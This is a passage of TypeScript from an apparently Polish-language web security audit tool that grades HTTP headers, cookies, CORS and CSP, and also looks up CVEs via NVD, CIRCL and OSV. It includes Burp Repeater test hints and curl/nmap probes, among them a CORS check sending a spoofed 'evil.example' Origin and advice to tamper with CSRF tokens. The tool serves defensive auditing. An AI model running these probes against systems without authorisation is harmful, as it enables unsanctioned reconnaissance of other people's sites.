  const hasCors = ["access-control-allow-origin", "access-control-allow-credentials", "access-control-allow-methods", "access-control-allow-headers", "access-control-expose-headers"].some(key => values(key).length);
  if (acao === "*" && /^true$/i.test(acac || "")) corsIssues.push("Access-Control-Allow-Origin: * razem z Allow-Credentials: true — przeglądarki odrzucą taką kombinację, ale konfiguracja jest błędna i może wskazywać na nieświadome CORS.");
  else if (acao === "*") headerNotes.push("CORS: Access-Control-Allow-Origin: * — publiczny odczyt z dowolnego źródła; sprawdź, czy endpoint nie zwraca danych wrażliwych.");
  if (/^null$/i.test(acao || "")) corsIssues.push("Access-Control-Allow-Origin: null — akceptuje m.in. sandboxowane iframes i lokalne pliki; klasyczna słabość CORS.");
  if (acao && acao !== "*" && /^https?:\/\//i.test(acao) && hostname && !acao.includes(hostname) && !/\*/.test(acao)) headerNotes.push(`CORS: Allow-Origin wskazuje inne źródło (${acao}) — sprawdź, czy to zamierzone zaufanie.`);
  if (acam && /\*/.test(acam)) corsIssues.push("Access-Control-Allow-Methods zawiera * — zbyt szeroki zestaw metod.");
  if (acah && /\*/.test(acah)) corsIssues.push("Access-Control-Allow-Headers zawiera * — zbyt szeroki zestaw nagłówków.");
  if (acac && /^true$/i.test(acac) && !acao) corsIssues.push("Allow-Credentials: true bez jawnego Allow-Origin — konfiguracja niekompletna.");
  facts.headerFindings = uniq([...headerIssues, ...infoDisclosure.map(line => line.split(" — ")[0]), ...corsIssues, ...(sriIssues.length ? [`SRI: ${sriIssues.length} hostów bez integrity`] : []), ...(mixedContent.length ? [`Mixed content: ${uniq(mixedContent).length}`] : []), ...(facts.passwordFormCacheIssue ? ["Pola hasła bez no-store/private"] : [])]);
  facts.infoDisclosure = infoDisclosure.slice(0, 30);
  facts.corsIssues = corsIssues;
  if (hasCors) facts.corsEnabled = true;
  const commonHeaders = new Set(["date", "content-type", "content-length", "connection", "keep-alive", "server", "cache-control", "expires", "last-modified", "etag", "vary", "age", "via", "location", "content-encoding", "transfer-encoding", "accept-ranges", "content-language", "content-disposition", "set-cookie", "pragma", "alt-svc", "link", "x-frame-options", "x-content-type-options", "referrer-policy", "permissions-policy", "strict-transport-security", "content-security-policy", "content-security-policy-report-only", "cross-origin-opener-policy", "cross-origin-embedder-policy", "cross-origin-resource-policy", "access-control-allow-origin", "access-control-allow-credentials", "access-control-allow-methods", "access-control-allow-headers", "access-control-expose-headers", "allow", "www-authenticate", "proxy-authenticate", "upgrade", "trailer", "te"]);
  facts.uncommonHeaders = Object.keys(headers).filter(key => !commonHeaders.has(key) && !key.startsWith("x-cors-")).sort().slice(0, 30);
  facts.securityHeadersFound = valid;
  facts.securityHeadersMissing = missing;
  facts.securityHeaderIssues = uniq(headerIssues);
  facts.securityHeaderCount = valid.length + missing.length;
  facts.securityScore = Math.round(valid.length / Math.max(1, facts.securityHeaderCount) * 100);
  const grade = securityGrade(facts.securityScore);

  const edge = detectEdgeFromText(raw);
  const waf = detectWafFromText(raw);
  if (edge) facts.edgeProvider = mergeSignal(facts.edgeProvider, edge);
  if (waf) facts.waf = mergeSignal(facts.waf, waf);
  const rows: Row[] = [{ k: "Badany adres", v: used }];
  rows.push({ k: "Status końcowy", v: finalStatus });
  rows.push({ k: "Pobranie", v: `${headerSourceLabel} · HackerTarget śledzi przekierowania (łańcuch w kartach); treść strony pobierana z limitem odczytu 512 KB; sprawdzany HTTPS, a następnie HTTP` });
  if (fallbackRedirects.length) rows.push({ k: "Przekierowania", v: fallbackRedirects.join("\n") });
  if (contentType) rows.push({ k: "Typ odpowiedzi", v: contentType });
  if (first("content-length")) rows.push({ k: "Rozmiar odpowiedzi", v: `${first("content-length")} B${pageBody.length >= 524_288 ? " · odczytano tylko początek strony" : ""}` });
  if (server) rows.push({ k: "Serwer / banner", v: server });
  if (powered) rows.push({ k: "X-Powered-By", v: powered });
  if (facts.httpTitle) rows.push({ k: "Tytuł strony", v: facts.httpTitle });
  if (generator) rows.push({ k: "Generator wskazany w HTML", v: generator });
  if (facts.httpFinalUrl) rows.push({ k: "Końcowy URL", v: facts.httpFinalUrl });
  if (facts.httpMethods?.length) rows.push({ k: "Metody HTTP", v: facts.httpMethods.join(", ") });
  const pi = facts.pageInfo;
  if (pi) {
    if (pi.description) rows.push({ k: "Opis strony (meta)", v: pi.description.slice(0, 600) });
    if (pi.keywords) rows.push({ k: "Słowa kluczowe (meta)", v: pi.keywords.slice(0, 400) });
    if (pi.robots) rows.push({ k: "Robots (meta)", v: pi.robots });
    if (pi.canonical) rows.push({ k: "Canonical", v: pi.canonical });
    if (pi.lang) rows.push({ k: "Język strony", v: pi.lang });
    if (pi.icon) rows.push({ k: "Favicon", v: pi.icon });
    const social = [pi.ogTitle && `og:title: ${pi.ogTitle}`, pi.ogImage && `og:image: ${pi.ogImage}`, pi.theme && `theme-color: ${pi.theme}`, pi.viewport && `viewport: ${pi.viewport}`].filter(Boolean) as string[];
    if (social.length) rows.push({ k: "Metadane społecznościowe / widok", v: social.join("\n") });
    if (pi.forms || pi.scripts || pi.iframes) rows.push({ k: "Struktura strony", v: `formularze: ${pi.forms} · pola hasła: ${pi.passwordForms} · skrypty: ${pi.scripts} · iframe: ${pi.iframes}${pi.forms ? "\nFormularze warto sprawdzić pod kątem walidacji po stronie serwera, CSRF i rate limitingu." : ""}` });
    if (pi.comments.length) rows.push({ k: "Komentarze HTML (potencjalnie wrażliwe)", v: pi.comments.map(c => `• ${c}`).join("\n") });
    if (pi.emails.length) rows.push({ k: "Adresy e-mail w HTML", v: pi.emails.join(", ") });
    if (pi.endpoints.length) rows.push({ k: "Endpointy / API wyłapane z JS", v: pi.endpoints.join("\n") });
    if (pi.assets.length) {
      const assetHosts = new Map<string, number>();
      for (const asset of pi.assets) {
        let host = "własny";
        try { host = new URL(asset).hostname; } catch {}
        assetHosts.set(host, (assetHosts.get(host) || 0) + 1);
      }
      const hostList = Array.from(assetHosts.entries()).sort((a, b) => b[1] - a[1]).slice(0, 12).map(([h, n]) => `${h} (${n})`);
      rows.push({ k: "Zasoby JS/CSS (hosty)", v: `${pi.assets.length} plików · ${hostList.join(", ")}\nPrzykłady:\n${pi.assets.slice(0, 10).join("\n")}` });
    }
    if (pi.internalLinks.length) rows.push({ k: "Linki wewnętrzne", v: `${pi.internalLinks.length} unikalnych\n${pi.internalLinks.slice(0, 20).join("\n")}${pi.internalLinks.length > 20 ? "\n…" : ""}` });
    if (pi.externalLinks.length) {
      const linkHosts = uniq(pi.externalLinks.map(link => { try { return new URL(link).hostname; } catch { return ""; } }).filter(Boolean));
      rows.push({ k: "Linki zewnętrzne (hosty)", v: `${pi.externalLinks.length} linków · ${linkHosts.length} hostów\n${linkHosts.slice(0, 20).join(", ")}` });
    }
    if (pi.headings?.length) rows.push({ k: "Nagłówki treści (H1–H3)", v: pi.headings.join(" · ") });
    if (pi.jsonLdTypes?.length) rows.push({ k: "Dane strukturalne (JSON-LD)", v: `${pi.jsonLdTypes.join(", ")}\nTypy schema.org ujawniają charakter strony (organizacja, produkt, artykuł, aplikacja) i bywają źródłem nazw/domen.` });
    if (pi.metaAuthor) rows.push({ k: "Autor / wydawca (meta)", v: pi.metaAuthor });
    if (pi.metaRefresh) rows.push({ k: "Meta refresh", v: `${pi.metaRefresh}${/url=/i.test(pi.metaRefresh) ? " · przekierowanie po stronie klienta — sprawdź cel" : ""}` });
    if (pi.manifest) rows.push({ k: "Manifest PWA", v: pi.manifest });
    if (pi.inputs) rows.push({ k: "Pola formularzy", v: `${pi.inputs} pól${pi.hiddenInputs?.length ? ` · ukryte (${pi.hiddenInputs.length}): ${pi.hiddenInputs.slice(0, 20).join(", ")}` : ""}${pi.inlineScripts ? `\nskrypty inline: ${pi.inlineScripts}` : ""}${pi.eventHandlers ? ` · inline event handlers: ${pi.eventHandlers}` : ""}` });
    if (pi.sourceMaps?.length) rows.push({ k: "Source maps / debug", v: `⚠️ Ujawnione sourceMappingURL (${pi.sourceMaps.length}):\n${pi.sourceMaps.join("\n")}\nMapy źródłowe mogą ujawniać oryginalny kod, nazwy plików i komentarze. Usuń je z produkcji.` });
    if (pi.externalScriptHosts?.length) rows.push({ k: "Zewnętrzne hosty skryptów", v: `${pi.externalScriptHosts.length}: ${pi.externalScriptHosts.join(", ")}\nKażdy zewnętrzny host to zaufanie do dostawcy — wymagaj SRI lub hostuj skrypty lokalnie.` });
    if (facts.htmlSecrets?.length) rows.push({ k: "🔑 Potencjalne sekrety / tokeny w HTML", v: `⚠️ Znaleziono ${facts.htmlSecrets.length} podejrzanych wartości (zredagowane):\n${facts.htmlSecrets.join("\n")}\nTraktuj jako trop do ręcznej weryfikacji — część może być publicznymi identyfikatorami. Jeśli to prawdziwe sekrety: natychmiast rotuj klucze i usuń je z kodu.` });
  }
  const headerTech = (facts.technologies || []).filter(tech => (tech.source || "").split(" · ").some(source => /^(?:server|x-|via|alt-svc|Nazwa cookie:|Banner HTTP|HTML)/i.test(source)));
  if (headerTech.length) rows.push({ k: "Wykryte aplikacje / komponenty", v: uniq(headerTech.map(tech => `${tech.name}${tech.version ? ` ${tech.version}` : " · wersji nie ujawniono"} · ${tech.source}`)).slice(0, 25).join("\n") });
  const infra = ["via", "x-cache", "x-cache-hits", "x-served-by", "cf-ray", "x-amz-cf-id", "x-vercel-id", "server-timing", "location", "last-modified", "cache-control", "vary", "alt-svc"]
    .flatMap(key => values(key).map(value => `${key}: ${value}`));
  if (infra.length) rows.push({ k: "Proxy, cache i dostarczanie", v: infra.slice(0, 20).join("\n") });
  if (facts.edgeProvider) rows.push({ k: "CDN / reverse proxy (sygnał)", v: facts.edgeProvider });
  if (facts.waf) rows.push({ k: "WAF (sygnał)", v: `${facts.waf} · wskaźnik odpowiedzi, nie potwierdzenie konfiguracji` });
  rows.push({ k: "Nagłówki ochronne", v: `${valid.length}/${facts.securityHeaderCount} rozpoznanych · ocena ${grade.grade} (${grade.label}) · wynik orientacyjny ${facts.securityScore}%${!secureProbe ? " · HSTS pominięto, ponieważ odpowiedź pochodzi z HTTP" : ""}` });
  if (valid.length) rows.push({ k: "Znalezione zabezpieczenia", v: valid.join("\n") });
  if (missing.length) rows.push({ k: "Niezaobserwowane zabezpieczenia", v: missing.join("\n") });
  if (headerIssues.length) rows.push({ k: "Uwagi do konfiguracji", v: headerIssues.join("\n") });
  if (headerNotes.length) rows.push({ k: "Dodatkowe obserwacje nagłówków", v: headerNotes.join("\n") });
  if (facts.infoDisclosure?.length) rows.push({ k: "Nagłówki ujawniające informacje", v: `${facts.infoDisclosure.join("\n")}${versionExposed.length ? `\nStack traces / debug: ${versionExposed.join(", ")} — rozważ usunięcie wersji z nagłówków produkcyjnych.` : ""}` });
  if (facts.corsIssues?.length) rows.push({ k: "CORS — problemy", v: facts.corsIssues.join("\n") });
  if (facts.corsEnabled) rows.push({ k: "CORS — konfiguracja", v: [acao && `Access-Control-Allow-Origin: ${acao}`, acac && `Allow-Credentials: ${acac}`, acam && `Allow-Methods: ${acam}`, acah && `Allow-Headers: ${acah}`].filter(Boolean).join("\n") || "Nagłówki CORS obecne, ale bez Allow-Origin." });
  if (facts.uncommonHeaders?.length) rows.push({ k: "Nietypowe / dodatkowe nagłówki", v: `${facts.uncommonHeaders.join(", ")}\nObecność nietypowych nagłówków bywa wskazówką stosu technologicznego lub pośredników; sprawdź, czy nie ujawniają wersji lub hostów wewnętrznych.` });
  if (facts.sriIssues?.length) rows.push({ k: "SRI / integralność zasobów", v: `⚠️ Zasoby cross-origin bez atrybutu integrity: ${facts.sriIssues.join(", ")}\nBez SRI przejęcie CDN lub dostawcy skryptu pozwala wstrzyknąć dowolny kod do strony. Wymagaj integrity + crossorigin dla krytycznych bibliotek.` });
  else if (pageInfo.assets.length) rows.push({ k: "SRI / integralność zasobów", v: "Nie znaleziono zewnętrznych skryptów/CSS bez atrybutu integrity w odczytanym fragmencie HTML (lub wszystkie zasoby są własne)." });
  if (facts.mixedContent?.length) rows.push({ k: "Mixed content", v: `⚠️ Zasoby/łącza HTTP na stronie HTTPS (${facts.mixedContent.length}):\n${facts.mixedContent.slice(0, 15).join("\n")}\nPrzeglądarki mogą blokować aktywne zasoby HTTP; to także ryzyko przechwycenia i modyfikacji.` });
  if (facts.formFindings?.length) rows.push({ k: "Formularze — metoda, action, CSRF", v: `${facts.formFindings.join("\n")}\nAnaliza jest heurystyczna: brak tokenu w HTML nie zawsze oznacza brak ochrony (może być ustawiany przez JS lub cookie).` });
  if (facts.pageFindings?.length) rows.push({ k: "⚠️ HTML — zależności i ryzyka frontendu", v: facts.pageFindings.join("\n") + "\nWnioski zależą od fragmentu HTML (64 KB); elementy mogą być dodawane dynamicznie przez JavaScript." });
  const cacheRow = [
    facts.cacheControl && `Cache-Control: ${facts.cacheControl}`,
    facts.passwordFormCacheIssue,
  ].filter(Boolean).join("\n");
  if (cacheRow) rows.push({ k: "Cache-Control / formularze", v: cacheRow });
  if (facts.xRobotsTag) rows.push({ k: "X-Robots-Tag", v: `${facts.xRobotsTag}\nDyrektywa dla robotów; może ujawniać noindex/nofollow lub celowo ukrywać treść przed wyszukiwarkami.` });
  if (facts.reportingHeaders?.length) rows.push({ k: "Raportowanie / CT / NEL", v: `${facts.reportingHeaders.join("\n")}\nNagłówki raportowania błędów i Certificate Transparency. NEL/Report-To wymagają poprawnego endpointu; Expect-CT jest wycofywany na rzecz domyślnego CT.` });
  const encodingBits = [facts.charset && `charset: ${facts.charset}`, facts.compression && `kompresja: ${facts.compression}`, first("vary") && `Vary: ${first("vary")}`, first("accept-ranges") && `Accept-Ranges: ${first("accept-ranges")}`].filter(Boolean) as string[];
  if (encodingBits.length) rows.push({ k: "Kodowanie / kompresja / cache", v: encodingBits.join(" · ") });
  rows.push({ k: "Ograniczenia odczytu", v: "Żądanie nie wysyła cookies ani danych logowania, a treść odpowiedzi jest czytana maksymalnie do 64 KB. Publiczne proxy może ukryć Set-Cookie albo zmienić nagłówki. „Niezaobserwowane” oznacza brak nagłówka w odczytanej odpowiedzi — proxy lub wariant odpowiedzi mogą mieć wpływ na wynik." });
  if (cspDirectives.size) {
    rows.push({ k: "CSP — dyrektywy", v: Array.from(cspDirectives.entries()).map(([name, tokens]) => `${name} ${tokens.join(" ")}`.trim()).join("\n") });
    const cspSummary: string[] = [];
    for (const key of ["default-src", "script-src", "style-src", "img-src", "connect-src", "frame-ancestors", "object-src", "base-uri", "form-action"]) if (cspHas(key)) cspSummary.push(`${key}: ${(cspDirectives.get(key) || []).join(" ")}`);
    if (cspSummary.length) rows.push({ k: "CSP — kluczowe dyrektywy", v: cspSummary.join("\n") });
  }
  if (cspValues.length) rows.push({ k: "CSP (egzekwowana)", v: cspValues.join("\n---\n").slice(0, 2500) });
  if (cspReportValues.length) rows.push({ k: "CSP Report-Only", v: cspReportValues.join("\n---\n").slice(0, 1500) });
  if (hstsValue) {
    const hstsMax = /max-age\s*=\s*(\d+)/i.exec(hstsValue);
    const hstsDays = hstsMax ? Math.round(Number(hstsMax[1]) / 86400) : undefined;
    rows.push({ k: "HSTS — analiza", v: `${hstsValue}${!secureProbe ? " · odebrano po HTTP, ta odpowiedź nie ustanawia HSTS" : ""}${hstsDays !== undefined ? ` · ≈ ${hstsDays} dni` : ""} · ${/includeSubDomains/i.test(hstsValue) ? "obejmuje subdomeny" : "nie obejmuje subdomen"} · ${/preload/i.test(hstsValue) ? "preload" : "brak preload"}` });
  }
  if (permissionsFeatures.length) rows.push({ k: "Permissions-Policy — funkcje", v: permissionsFeatures.slice(0, 30).join("\n") });
  if (cookies.length) {
    const persistent = cookieSummaries.filter(line => /Max-Age=|Expires=/.test(line)).length;
    const insecure = cookieSummaries.filter(line => !/Secure/.test(line)).length;
    const noHttpOnly = cookieSummaries.filter(line => !/HttpOnly/.test(line)).length;
    const noSameSite = cookieSummaries.filter(line => !/SameSite=/.test(line)).length;
    const prefixes = cookieSummaries.filter(line => /__Secure-|__Host-|__Http-/i.test(line)).length;
    rows.push({ k: "Cookies — przegląd", v: `${cookies.length} cookies · sesyjne: ${cookies.length - persistent} · trwałe: ${persistent}\nbez Secure: ${insecure} · bez HttpOnly: ${noHttpOnly} · bez SameSite: ${noSameSite} · z prefiksem bezpieczeństwa: ${prefixes}` });
    rows.push({ k: "Cookies (wartości ukryte)", v: cookieSummaries.slice(0, 25).join("\n") });
  } else rows.push({ k: "Cookies", v: "Źródło nagłówków nie zwróciło nagłówka Set-Cookie, więc flag Secure / HttpOnly / SameSite nie można ocenić z tego źródła." });
  if (cookieIssues.length) rows.push({ k: "Problemy cookie", v: cookieIssues.slice(0, 20).join("\n") });
  const displayHeaders = Object.keys(headers).sort().map(key => key === "set-cookie"
    ? cookies.map(cookie => {
      const [pair = "", ...attrs] = cookie.split(";");
      const name = pair.split("=", 1)[0].trim();
      return `${name}=${attrs.map(attr => attr.trim()).join("; ")}`;
    }).map(line => `  ${line}`).join("\n")
    : values(key).map(value => `  ${value}`).join("\n")
  ).join("\n");
  rows.push({ k: "Nagłówki odpowiedzi celu", v: displayHeaders.slice(0, 12_000) + (displayHeaders.length > 12_000 ? "\n… obcięto długi wynik" : "") || "Serwer nie zwrócił dodatkowych nagłówków." });
  {
    const hostH = hostname || ip || "<host>";
    const originH = (() => { try { return new URL(facts.httpFinalUrl || `https://${hostH}/`).origin; } catch { return `https://${hostH}`; } })();
    const prio: string[] = [];
    const repeater: string[] = [];
    if (facts.corsIssues?.length) {
      prio.push(`🔴 CORS (${facts.corsIssues.length}): ${facts.corsIssues.slice(0, 3).join("; ")} — zawęź Allow-Origin do listy zaufanych źródeł, usuń wildcard przy credentials.`);
      repeater.push("CORS: Repeater → dodaj/zamień Origin: https://evil.example oraz Origin: null; podatne, gdy ACAO odbija obcy Origin, a ACAC=true. Sprawdź też wariant z cookie sesyjnym ofiary (tylko konta testowe).");
    }
    if (facts.cookieIssues?.length) {
      prio.push(`🟠 Cookies (${facts.cookieIssues.length}): ${facts.cookieIssues.slice(0, 3).join("; ")} — ustaw Secure, HttpOnly, SameSite i rotację sesji po logowaniu.`);
      repeater.push("Cookies: Proxy → HTTP history → Set-Cookie; porównaj cookie przed/po logowaniu i po wylogowaniu, sprawdź Domain/Path/prefix __Host-/__Secure-, brak Secure/HttpOnly/SameSite oraz czy token sesji się zmienia.");
    }
    if (missing.length) {
      prio.push(`🟠 Brakujące nagłówki (${missing.length}): ${missing.join(", ")} — wdróż w kolejności HSTS → X-Content-Type-Options → Referrer-Policy → X-Frame-Options/CSP frame-ancestors → CSP (najpierw Report-Only).`);
      repeater.push(`Brakujące nagłówki: Repeater na kilku ścieżkach (/, /login, /api) — sprawdź, czy nagłówki są spójne; HSTS tylko po HTTPS. Nie oceniaj CSP wyłącznie po obecności — sprawdź brak unsafe-inline/unsafe-eval i wildcard *.`);
    }
    if (headerIssues.length) {
      prio.push(`🟠 Uwagi do konfiguracji (${headerIssues.length}): ${headerIssues.slice(0, 4).join("; ")}`);
      repeater.push("Osłabienia nagłówków: Repeater — porównaj politykę CSP/HSTS/X-Frame-Options dla strony głównej i panelu logowania; sprawdź, czy nagłówki nie są usuwane przy przekierowaniu lub na innym hoście.");
    }
    if (facts.infoDisclosure?.length) {
      prio.push(`🟡 Ujawnienia w nagłówkach (${facts.infoDisclosure.length}): ${facts.infoDisclosure.slice(0, 4).join("; ")} — ukryj wersje i hosty wewnętrzne (Server, X-Powered-By, X-Debug-Token, Via).`);
      repeater.push("Info disclosure: Repeater — sprawdź, czy nagłówki Server/X-Powered-By/X-AspNet-Version ujawniają dokładną wersję; skoreluj z exploit matrix. Nagłówki są wskazówką, nie dowodem podatności.");
    }
    if (facts.htmlSecrets?.length) {
      prio.push(`🔴 Sekrety/tokeny w HTML (${facts.htmlSecrets.length}): zweryfikuj ręcznie i rotuj prawdziwe klucze — usuń z kodu i historii repozytorium.`);
      repeater.push("Sekrety w HTML: HTTP history → filtr po fragmencie wartości (nie loguj pełnego sekretu); ustal, które odpowiedzi/pliki JS ujawniają wartość i czy klucz jest aktywny.");
    }
    if (facts.sriIssues?.length || facts.mixedContent?.length) {
      prio.push(`🟠 Integralność zasobów: ${[facts.sriIssues?.length ? `bez SRI: ${facts.sriIssues.length} hostów` : "", facts.mixedContent?.length ? `mixed content: ${facts.mixedContent.length}` : ""].filter(Boolean).join(" · ")} — dodaj integrity/crossorigin lub hostuj zasoby lokalnie; przenieś wszystko na HTTPS.`);
      repeater.push("SRI/mixed content: Site map → zidentyfikuj skrypty CSS/JS z HTTP lub bez integrity; w Repeaterze sprawdź, czy nagłówki odpowiedzi pozwalają na podmianę (brak SRI = ryzyko przejęcia CDN).");
    }
    if (facts.formFindings?.length || facts.pageFindings?.length) {
      prio.push(`🟡 Formularze/frontend (${(facts.formFindings?.length || 0) + (facts.pageFindings?.length || 0)} ustaleń): sprawdź CSRF, metodę POST dla haseł, action po HTTPS, rel=noopener, CSP form-action/frame-src.`);
      repeater.push("Formularze: Intercept wysyłki → sprawdź POST/HTTPS, token CSRF (usuń/podmień), walidację serwerową (zmień/usuń pole), nagłówki Origin/Referer; porównaj odpowiedź z poprawnym żądaniem.");
    }
    if (facts.httpMethods?.length) {
      const risky = facts.httpMethods.filter(m => ["PUT", "DELETE", "PATCH", "TRACE", "CONNECT"].includes(m));
      if (risky.length) {
        prio.push(`🟠 Ryzykowne metody HTTP (${risky.join(", ")}): wyłącz nieużywane metody i wymuś kontrolę dostępu.`);
        repeater.push(`Metody HTTP (${risky.join(", ")}): Repeater — OPTIONS na spokojnym zasobie, potem TRACE/PUT/DELETE tylko w RoE; porównaj Allow i statusy z GET.`);
      }
    }
    if (facts.uncommonHeaders?.length) prio.push(`🔵 Nietypowe nagłówki (${facts.uncommonHeaders.length}): ${facts.uncommonHeaders.slice(0, 8).join(", ")} — sprawdź, czy nie ujawniają stosu, hostów wewnętrznych lub mechanizmów debug.`);
    if (!prio.length) prio.push("Brak istotnych sygnałów w nagłówkach w tej sesji — potwierdź na żywo: curl -skI, przeglądarka DevTools oraz test na kilku ścieżkach (/, /login, /api).");
    if (!repeater.length) repeater.push("Baseline: Repeater na /, /login i pierwszym endpoincie z JS — porównaj nagłówki, cookies i body; odejmij nagłówki dodawane przez CDN/WAF (Via, CF-Ray, Server-Timing).");
    rows.push({ k: "🎯 Priorytet napraw i weryfikacji (nagłówki → wpływ → kolejność)", v: prio.map((line, i) => `${i + 1}. ${line}`).join("\n") });
    rows.push({ k: "🧪 Testy w Burp Repeater — per ustalenie (akcja → oczekiwany dowód)", v: repeater.join("\n") });
    const curlChecks = [
      `curl -skI ${originH}/ | grep -iE 'server|x-powered-by|x-generator|strict-transport-security|content-security-policy|x-frame-options|x-content-type-options|referrer-policy|permissions-policy|set-cookie'`,
      `curl -skI -H 'Origin: https://evil.example' ${originH}/ | grep -iE 'access-control|vary'`,
      `curl -sk -D - -o /dev/null ${originH}/ · curl -skIL ${originH}/ | grep -iE '^HTTP/|^location:'`,
      `curl -sk ${originH}/ | grep -ioE '<(script|link|form|iframe)[^>]*(src|href|action)=[^>]*>' | head -n 30`,
      `whatweb -a 3 ${originH}/ · nmap -Pn -p 80,443 --script http-headers,http-methods ${hostH}`,
    ];
    const links = [
      linkHtml(`https://securityheaders.com/?q=${encodeURIComponent(originH)}&followRedirects=on`, "SecurityHeaders.com"),
      linkHtml(`https://observatory.mozilla.org/analyze/${encodeURIComponent(hostH)}`, "Mozilla Observatory"),
      linkHtml(`https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy`, "MDN: CSP"),
      linkHtml(`https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security`, "MDN: HSTS"),
      linkHtml(`https://csp-evaluator.withgoogle.com/?csp=${encodeURIComponent(cspValues[0] || "")}`, "CSP Evaluator"),
    ].join(" · ");
    rows.push({ k: "⌨️ Szybka weryfikacja nagłówków (curl/nmap) i linki do walidatorów", v: `${curlChecks.join("\n")}\n\n${links}`, html: true });
  }
  out.push({ title: "🧩 Nagłówki HTTP / aplikacja", rows });
}
const TECH_TO_CPE: Record<string, string> = {
  "nginx": "nginx:nginx", "apache": "apache:http_server", "apache http server": "apache:http_server",
  "microsoft iis": "microsoft:internet_information_services", "php": "php:php", "openssh": "openbsd:openssh",
  "openssl": "openssl:openssl", "wordpress": "wordpress:wordpress", "drupal": "drupal:drupal",
  "jquery": "jquery:jquery", "tomcat": "apache:tomcat", "jetty": "eclipse:jetty",
  "express.js": "expressjs:express", "next.js": "vercel:next.js", "laravel": "laravel:laravel",
  "django": "djangoproject:django", "ruby on rails": "rubyonrails:rails", "codeigniter": "codeigniter:codeigniter",
  "openresty": "openresty:openresty", "litespeed": "litespeedtech:litespeed_web_server", "caddy": "caddyserver:caddy",
};
function fullCpe(match: string): string {
  const parts = match.split(":");
  if (parts.length >= 13) return match;
  return match + ":*".repeat(13 - parts.length);
}
async function nvdByCpe(match: string): Promise<{ ids: string[]; total: number; error?: boolean }> {
  const base = "https://services.nvd.nist.gov/rest/json/cves/2.0";
  const query = `cpeName=${encodeURIComponent(fullCpe(match))}&isVulnerable`;
  // NVD returns results ordered by publication date. Fetch the first page so
  // the examples are current; jumping to total-pageSize selected the oldest page.
  const src = await getJson(`${base}?${query}&resultsPerPage=30`);
  if (!src) return { ids: [], total: 0, error: true };
  const total = Number(src.totalResults ?? 0);
  if (!total) return { ids: [], total: 0 };
  const ids: string[] = uniq<string>(((src?.vulnerabilities || []) as any[]).map((v: any) => v?.cve?.id).filter(Boolean).map((x: any) => String(x).toUpperCase()));
  return { ids, total };
}
async function circlByProduct(vendor: string, product: string): Promise<string[]> {
  const d = await getJson(`https://cve.circl.lu/api/search/${encodeURIComponent(vendor)}/${encodeURIComponent(product)}`);
  const results = d?.results;
  if (!results || typeof results !== "object") return [];
  const ids: string[] = [];
  for (const bucket of Object.values(results)) {
    if (!Array.isArray(bucket)) continue;
    for (const item of bucket as any[]) {
      const obj = Array.isArray(item) ? item[1] : item;
      const id = obj?.id || obj?.cveMetadata?.cveId;
      if (id && /^CVE-\d{4}-\d+$/i.test(String(id))) ids.push(String(id).toUpperCase());
    }
  }
  return uniq(ids).sort((a, b) => b.localeCompare(a, undefined, { numeric: true })).slice(0, 40);
}
/** Heurystyczne mapowanie nazw technologii wykrytych na celu → pakiety OSV.dev (tylko jednoznaczne, popularne biblioteki). */
const OSV_PACKAGE_MAP: Array<{ names: string[]; ecosystem: string; pkg: string }> = [
  // npm
  { names: ["jquery"], ecosystem: "npm", pkg: "jquery" },
  { names: ["jquery ui"], ecosystem: "npm", pkg: "jquery-ui" },
  { names: ["jquery validation"], ecosystem: "npm", pkg: "jquery-validation" },
  { names: ["bootstrap"], ecosystem: "npm", pkg: "bootstrap" },
  { names: ["react"], ecosystem: "npm", pkg: "react" },
  { names: ["react-dom"], ecosystem: "npm", pkg: "react-dom" },
  { names: ["vue.js", "vue"], ecosystem: "npm", pkg: "vue" },
  { names: ["next.js", "nextjs"], ecosystem: "npm", pkg: "next" },
  { names: ["nuxt.js", "nuxt"], ecosystem: "npm", pkg: "nuxt" },
  { names: ["express.js", "express"], ecosystem: "npm", pkg: "express" },
  { names: ["lodash"], ecosystem: "npm", pkg: "lodash" },
  { names: ["moment.js", "moment"], ecosystem: "npm", pkg: "moment" },
  { names: ["handlebars"], ecosystem: "npm", pkg: "handlebars" },
  { names: ["dompurify"], ecosystem: "npm", pkg: "dompurify" },
  { names: ["axios"], ecosystem: "npm", pkg: "axios" },
  { names: ["underscore"], ecosystem: "npm", pkg: "underscore" },
  { names: ["d3.js", "d3"], ecosystem: "npm", pkg: "d3" },
  { names: ["chart.js"], ecosystem: "npm", pkg: "chart.js" },
  { names: ["socket.io"], ecosystem: "npm", pkg: "socket.io" },
  { names: ["webpack"], ecosystem: "npm", pkg: "webpack" },
  { names: ["vite"], ecosystem: "npm", pkg: "vite" },
  { names: ["core-js"], ecosystem: "npm", pkg: "core-js" },
  { names: ["tinymce"], ecosystem: "npm", pkg: "tinymce" },
  { names: ["modernizr"], ecosystem: "npm", pkg: "modernizr" },
  { names: ["select2"], ecosystem: "npm", pkg: "select2" },
  { names: ["jsonwebtoken"], ecosystem: "npm", pkg: "jsonwebtoken" },
  { names: ["mongoose"], ecosystem: "npm", pkg: "mongoose" },
  { names: ["sequelize"], ecosystem: "npm", pkg: "sequelize" },
  // PyPI
  { names: ["django"], ecosystem: "PyPI", pkg: "Django" },
  { names: ["flask"], ecosystem: "PyPI", pkg: "Flask" },
  { names: ["fastapi"], ecosystem: "PyPI", pkg: "fastapi" },
  { names: ["starlette"], ecosystem: "PyPI", pkg: "starlette" },
  { names: ["requests"], ecosystem: "PyPI", pkg: "requests" },
  { names: ["urllib3"], ecosystem: "PyPI", pkg: "urllib3" },
  { names: ["jinja2"], ecosystem: "PyPI", pkg: "Jinja2" },
  { names: ["werkzeug"], ecosystem: "PyPI", pkg: "Werkzeug" },
  { names: ["pillow"], ecosystem: "PyPI", pkg: "Pillow" },
  { names: ["numpy"], ecosystem: "PyPI", pkg: "numpy" },
  { names: ["pandas"], ecosystem: "PyPI", pkg: "pandas" },
  { names: ["sqlalchemy"], ecosystem: "PyPI", pkg: "SQLAlchemy" },
  { names: ["celery"], ecosystem: "PyPI", pkg: "celery" },
  { names: ["scrapy"], ecosystem: "PyPI", pkg: "Scrapy" },
  { names: ["tornado"], ecosystem: "PyPI", pkg: "tornado" },
  { names: ["aiohttp"], ecosystem: "PyPI", pkg: "aiohttp" },
  { names: ["pyyaml"], ecosystem: "PyPI", pkg: "PyYAML" },
  { names: ["cryptography"], ecosystem: "PyPI", pkg: "cryptography" },
  { names: ["paramiko"], ecosystem: "PyPI", pkg: "paramiko" },
  { names: ["gunicorn"], ecosystem: "PyPI", pkg: "gunicorn" },
